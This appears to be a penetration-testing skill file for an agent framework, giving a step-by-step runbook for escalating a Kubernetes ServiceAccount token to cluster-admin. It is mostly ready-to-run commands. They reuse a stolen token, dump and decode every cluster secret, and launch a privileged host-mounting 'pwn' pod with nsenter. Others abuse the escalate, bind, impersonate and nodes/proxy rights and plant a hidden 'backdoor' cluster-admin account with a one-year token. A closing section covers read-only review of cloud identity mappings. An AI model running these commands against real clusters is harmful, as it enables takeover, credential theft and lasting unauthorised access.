---
name: Kubernetes RBAC privilege escalation
description: Finds a path from a service account to cluster admin through exec, secrets, bind, escalate or impersonate rights. Use when you hold a cluster token.
category: Cloud and containers
keywords: [kubectl auth can-i, ClusterRole, pods/exec, pods/portforward, "system:masters", ServiceAccount]
roe_tier: operator-go
version: "1.1.0"
---

> Ported from Decepticon v2.2.2 (BitterSecurity, Apache-2.0) and modified for Oddjob. See LICENSE-THIRD-PARTY. Commands here are run by the operator from an authorised testing host: Ghosts run only their own task kinds. Record results in Oddjob (add_finding, add_logbook_entry). Stay inside scope and the rules of engagement.

# Kubernetes RBAC privilege escalation

You have a Kubernetes ServiceAccount token (from a pod escape, kubeconfig leak, or compromised CI runner). Find the path from this SA to cluster-admin.

## Phase 1: Enumerate current permissions

```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)
APISERVER=https://kubernetes.default.svc

# Set up kubectl with the stolen token
kubectl config set-credentials hacked --token="$TOKEN"
kubectl config set-cluster c --server=$APISERVER --insecure-skip-tls-verify
kubectl config set-context c --cluster=c --user=hacked --namespace=$NS
kubectl config use-context c

# Enumerate everything you can do
kubectl auth can-i --list                    # in your namespace
kubectl auth can-i --list --all-namespaces   # cluster-wide (often forbidden — that's a signal too)
kubectl auth can-i '*' '*' --all-namespaces  # are you cluster-admin?

# Get your role bindings
kubectl get rolebindings,clusterrolebindings -A -o json | jq '.items[] | select(.subjects[]?.name | contains("YOUR_SA_NAME"))'
```

## Phase 2: Classic escalation paths

### 2.1 `pods/exec` or `pods/attach` on a privileged pod

If you can `exec` into a pod that has a privileged SecurityContext or a sensitive volume mount, you take that pod's identity:

```bash
# Find pods you can exec into
kubectl auth can-i create pods/exec
# Find privileged pods
kubectl get pods -A -o json | jq '.items[] | select(.spec.containers[]?.securityContext?.privileged == true) | "\(.metadata.namespace)/\(.metadata.name)"'

# Exec → escape (see k8s-pod-escape skill)
kubectl exec -it -n kube-system privileged-pod-name -- /bin/sh
```

### 2.2 `secrets get/list` cluster-wide

```bash
# Dump every secret in the cluster
kubectl get secrets -A -o json > all_secrets.json
# Service-account tokens, image-pull secrets, custom-application secrets — all here
jq -r '.items[] | select(.type=="kubernetes.io/service-account-token") | "\(.metadata.namespace)/\(.metadata.name): \(.data.token | @base64d)"' all_secrets.json | head

# Pick a more-privileged SA token and re-authenticate
NEW_TOKEN=$(kubectl get secret -n kube-system $(kubectl get sa -n kube-system -o name | head -1 | cut -d/ -f2)-token-XXXXX -o jsonpath='{.data.token}' | base64 -d)
kubectl --token="$NEW_TOKEN" auth can-i '*' '*' --all-namespaces
```

### 2.3 `create pods` — run a privileged pod yourself

Even without exec on existing pods, if you can CREATE pods you can build one that mounts the host:

```bash
cat <<EOF | kubectl apply -f -
apiVersion: v1
kind: Pod
metadata:
  name: pwn
spec:
  hostPID: true
  hostNetwork: true
  containers:
  - name: pwn
    image: alpine
    command: ["nsenter", "-t", "1", "-m", "-u", "-i", "-n", "-p", "sh"]
    securityContext:
      privileged: true
    volumeMounts:
    - name: host
      mountPath: /host
  volumes:
  - name: host
    hostPath:
      path: /
EOF
kubectl exec -it pwn -- /bin/sh
```

If PSP / Pod Security Admission blocks `privileged: true`, downgrade gradually: hostPath: /, hostPID alone, capabilities: [SYS_ADMIN], etc. PSA's `restricted` profile blocks all of these; `baseline` blocks privileged + hostPath but allows hostPID; `privileged` allows everything.

### 2.4 `escalate` verb

The `escalate` verb on `roles`/`clusterroles` lets you create a role with permissions you DON'T have:

```bash
kubectl auth can-i escalate clusterroles
# If "yes":
cat <<EOF | kubectl apply -f -
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: total-pwn
rules:
- apiGroups: ["*"]
  resources: ["*"]
  verbs: ["*"]
EOF
# Then bind it to your SA
kubectl create clusterrolebinding pwn --clusterrole=total-pwn --serviceaccount=$NS:default
```

### 2.5 `bind` verb

The `bind` verb lets you bind an existing higher-privilege ClusterRole to your SA:

```bash
kubectl auth can-i create clusterrolebindings
# OR
kubectl auth can-i bind clusterroles
# Either gives you escalation to cluster-admin:
kubectl create clusterrolebinding pwn --clusterrole=cluster-admin --serviceaccount=$NS:default
```

### 2.6 `impersonate` verb

```bash
kubectl auth can-i impersonate users
# If yes, impersonate cluster-admin:
kubectl --as=system:admin auth can-i '*' '*' --all-namespaces
kubectl --as=system:admin get secrets -A
# Or impersonate a group:
kubectl --as=anything --as-group=system:masters get secrets -A
```

### 2.7 `nodes/proxy` — bypass RBAC via kubelet

```bash
kubectl auth can-i get nodes/proxy
# If yes, talk to the kubelet directly (bypasses the API server's RBAC)
kubectl proxy --port=8080 &
curl -sk http://localhost:8080/api/v1/nodes/$NODE/proxy/run/POD_NS/POD_NAME/CONTAINER -X POST -d 'cmd=id'
```

## Phase 3: Token persistence

```bash
# Create a long-lived SA token (k8s 1.24+ doesn't auto-mount tokens forever)
kubectl create token your-sa --duration=720h    # 30-day token

# Or create an SA + ClusterRoleBinding pair that survives revocation of yours
kubectl create sa backdoor -n kube-system
kubectl create clusterrolebinding backdoor --clusterrole=cluster-admin --serviceaccount=kube-system:backdoor
TOKEN=$(kubectl create token backdoor -n kube-system --duration=8760h)   # 1 year
```

## Managed clusters: who does the cloud let in?

On EKS, GKE and AKS a second list decides who is an administrator, and it is not in the RBAC objects. Check it with **given** read access. All of these only read.

| Service | Where identities are mapped | Look for |
|---|---|---|
| EKS | `kubectl -n kube-system get configmap aws-auth -o yaml`, and `aws eks list-access-entries --cluster-name NAME` | A role many people or a pipeline can assume in `system:masters`, or with `AmazonEKSClusterAdminPolicy` |
| GKE | `gcloud projects get-iam-policy PROJECT`, and cluster role bindings | `roles/container.admin` given widely. A binding to `system:authenticated` lets in **anyone with a Google account** |
| AKS | `az aks show -g GROUP -n NAME --query "{local:disableLocalAccounts,aad:aadProfile}"` | Local accounts still on: anyone who may list admin credentials skips Entra sign-in |

Then the other direction, from a pod to the cloud:

1. **Which identity does a pod get?** EKS: the `eks.amazonaws.com/role-arn` annotation on service accounts, or `aws eks list-pod-identity-associations`. GKE: `iam.gke.io/gcp-service-account`. AKS: `azure.workload.identity/client-id`.
2. **Is the trust narrow?** For EKS, read the role's trust policy. The `sub` condition must name one namespace and one service account. `StringLike` with `system:serviceaccount:*` lets any pod use the role.
3. **Can a pod reach the node's own identity?** If so, every pod shares it. Settings to read: the metadata hop limit on EKS (1 blocks ordinary pods), and whether Workload Identity is on for each GKE node pool. See `dcp-cloud-imds-pivot`.
4. **Who can create a pod in a namespace with a strong identity?** That right equals the identity.

A mapping is proven by the setting and the identity you were given. Do not take a token from a pod or node to show it without a person's approval. A provider's own components with wide rights are normal; leave them out.

This section is drawn from secskills (trilwu/secskills, commit ca53957, MIT) and rewritten.

## References

- [Kubernetes RBAC docs](https://kubernetes.io/docs/reference/access-authn-authz/rbac/)
- BadPods (Bishop Fox) — every PSA bypass class
- DEFCON 30 "Hacking Kubernetes" — Madhu Akula / Andrew Martin
- KubiScan — tools for the defender side
